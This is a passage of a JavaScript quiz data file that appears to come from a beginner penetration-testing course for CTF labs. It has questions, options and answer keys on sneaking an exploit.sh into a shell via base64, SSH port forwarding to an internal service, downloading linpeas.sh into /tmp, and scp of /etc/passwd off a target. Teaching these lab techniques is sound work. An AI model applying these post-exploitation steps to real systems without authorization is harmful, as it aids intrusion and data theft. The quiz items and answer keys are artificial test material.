            '[Pick the Right Command 3 of 4] A strict firewall on the target blocks ALL outbound HTTP/wget connections, and you need to transfer a tiny 15-line `exploit.sh` script into your shell. Which method works without opening ANY new network connections?',
          options: [
            'The Base64 Copy-Paste Trick: run `base64 -w 0 exploit.sh` on your AttackBox, copy the text string, and run `echo "<string>" | base64 -d > exploit.sh` on the target',
            'Run `wget` on port 9999 instead',
            'Restart the target server',
            'Use `ss -tuln` to download the file'
          ],
          correctIndex: 0,
          explanation:
            'Spot on! Encoding a small file with `base64 -w 0` lets you paste it right through your existing terminal text stream and decode it with `base64 -d > exploit.sh`—zero extra network ports needed!'
        },
        {
          question:
            '[Pick the Right Command 4 of 4] You are logged into `10.10.10.15` via SSH, run `ss -tuln`, and discover an internal web app listening on `127.0.0.1:8080`. Which command run on your AttackBox lets you browse that internal web app in your own browser?',
          options: [
            '`ssh -L 8080:127.0.0.1:8080 cadet@10.10.10.15`',
            '`scp cadet@10.10.10.15:8080 .`',
            '`wget http://10.10.10.15:8080`',
            '`base64 -d 127.0.0.1:8080`'
          ],
          correctIndex: 0,
          explanation:
            'Correct! `ssh -L 8080:127.0.0.1:8080 cadet@10.10.10.15` builds a local port-forwarding tunnel from your AttackBox’s port 8080 straight to the target’s internal `127.0.0.1:8080` service.'
        },
        {
          question:
            '[Quick Check 1 — Why `tun0` IP Is Needed] When you start `python3 -m http.server 8000` on your AttackBox and want a TryHackMe/HTB target machine to download a file from you, why MUST you use your `tun0` IP (`10.9.x.x`) in the `wget` URL instead of `127.0.0.1` or `192.168.1.5`?',
          options: [
            'Because `127.0.0.1` tells the target to connect to ITSELF, and `192.168.1.5` is your private home Wi-Fi IP that cannot be reached from inside the CTF VPN tunnel',
            'Because Python only understands IP addresses starting with the number 10',
            'Because `tun0` makes downloads 100x faster than Wi-Fi',
            'It does not matter; `127.0.0.1` always reaches your AttackBox'
          ],
          correctIndex: 0,
          explanation:
            '100% right! On the target machine, `127.0.0.1` means the target itself, and your home Wi-Fi IP (`192.168.x.x`) is unreachable from the lab network. Only your `tun0` OpenVPN IP (`10.9.x.x`) is reachable across the VPN tunnel!'
        },
        {
          question:
            '[Quick Check 2 — Writable Linux Folders] When you catch a low-privilege foothold shell (like `www-data`), which two Linux directories are almost always world-writable so you can safely `cd` there and download `linpeas.sh`?',
          options: [
            '`/tmp` and `/dev/shm`',
            '`/root` and `/etc`',
            '`/bin` and `/sbin`',
            '`/usr/bin` and `/boot`'
          ],
          correctIndex: 0,
          explanation:
            'Correct! `/tmp` (temporary folder on disk) and `/dev/shm` (shared memory folder in RAM) have world-writable permissions (`drwxrwxrwt`) on virtually every Linux system.'
        },
        {
          question:
            '[Quick Check 3 — `curl -O` vs. Plain `curl`] What happens if you run plain `curl http://10.9.1.23:8000/linpeas.sh` without the capital `-O` flag (or `> linpeas.sh`)?',
          options: [
            '`curl` prints all 20,000 lines of `linpeas.sh` directly onto your terminal screen instead of saving it to a file on disk!',
            '`curl` deletes the file from your AttackBox',
            '`curl` automatically saves the file and runs it as root',
            '`curl` opens an SSH tunnel'
          ],
          correctIndex: 0,
          explanation:
            'Spot on! Unlike `wget` (which saves to a file by default), plain `curl` prints the response to standard output (`stdout`). Adding capital `-O` (`curl -O <url>`) tells `curl` to save the file to disk with its original name!'
        },
        {
          question:
            '[Quick Check 4 — `scp` Direction] Look at these two commands:\n(A) `scp linpeas.sh user@10.10.10.15:/tmp/`\n(B) `scp user@10.10.10.15:/etc/passwd .`\nWhich one UPLOADS to the target and which one DOWNLOADS from the target?',
          options: [
            '`scp` always works as `scp <FROM> <TO>`: so (A) UPLOADS `linpeas.sh` to the target’s `/tmp/`, and (B) DOWNLOADS `/etc/passwd` from the target to your current folder (`.`)',
            '(A) downloads and (B) uploads',
            'Both commands upload files to the target',
            'Both commands delete files on the target'
          ],
          correctIndex: 0,
          explanation:
            'Easy rule to remember forever: `scp <FROM> <TO>`. Put the local file first to upload; put `user@target:/path` first (and `.` second) to download!'
        },
        {
          question:
            '[Quick Check 5 — Reading `127.0.0.1:8080` in `ss -tuln`] Why did an internal web service listening on `127.0.0.1:8080` NOT show up when you ran `nmap -p- 10.10.10.15` from your AttackBox?',
          options: [
            'Because Nmap cannot scan port 8080',
            'Because `127.0.0.1` is the internal loopback address—a service bound to `127.0.0.1:8080` only accepts connections originating from inside that machine itself',
            'Because port 8080 uses UDP instead of TCP',
            'Because you forgot to run `ls -la` first'
          ],
          correctIndex: 1,
          explanation:
            'Exactly! Anything bound to `127.0.0.1` ignores packets arriving from outside network cards (`eth0`). You can only see it once you are inside the machine (`ss -tuln`) and reach it locally or via an SSH tunnel.'
        },
        {
          question:
            '[Quick Check 6 — Decoding `ssh -L 9000:127.0.0.1:8080 user@10.10.10.15`] If you run `ssh -L 9000:127.0.0.1:8080 user@10.10.10.15` on your AttackBox, what URL do you type into your AttackBox browser, and which internal port on the target does it connect you to?',
          options: [
            'You visit `http://localhost:9000` on your AttackBox, and SSH forwards your traffic to `127.0.0.1:8080` on the target',
            'You visit `http://localhost:8080` on your AttackBox, and it connects to port `9000` on the target',
            'You visit `http://10.10.10.15:9000`',
            'You visit `http://127.0.0.1:22`'
          ],
          correctIndex: 0,
          explanation:
            'Nailed it! In `-L 9000:127.0.0.1:8080`, the FIRST number (`9000`) is the local port opened on YOUR machine (`http://localhost:9000`), and `127.0.0.1:8080` is the internal destination on the target!'
        }
      ]
    }
  ]
};
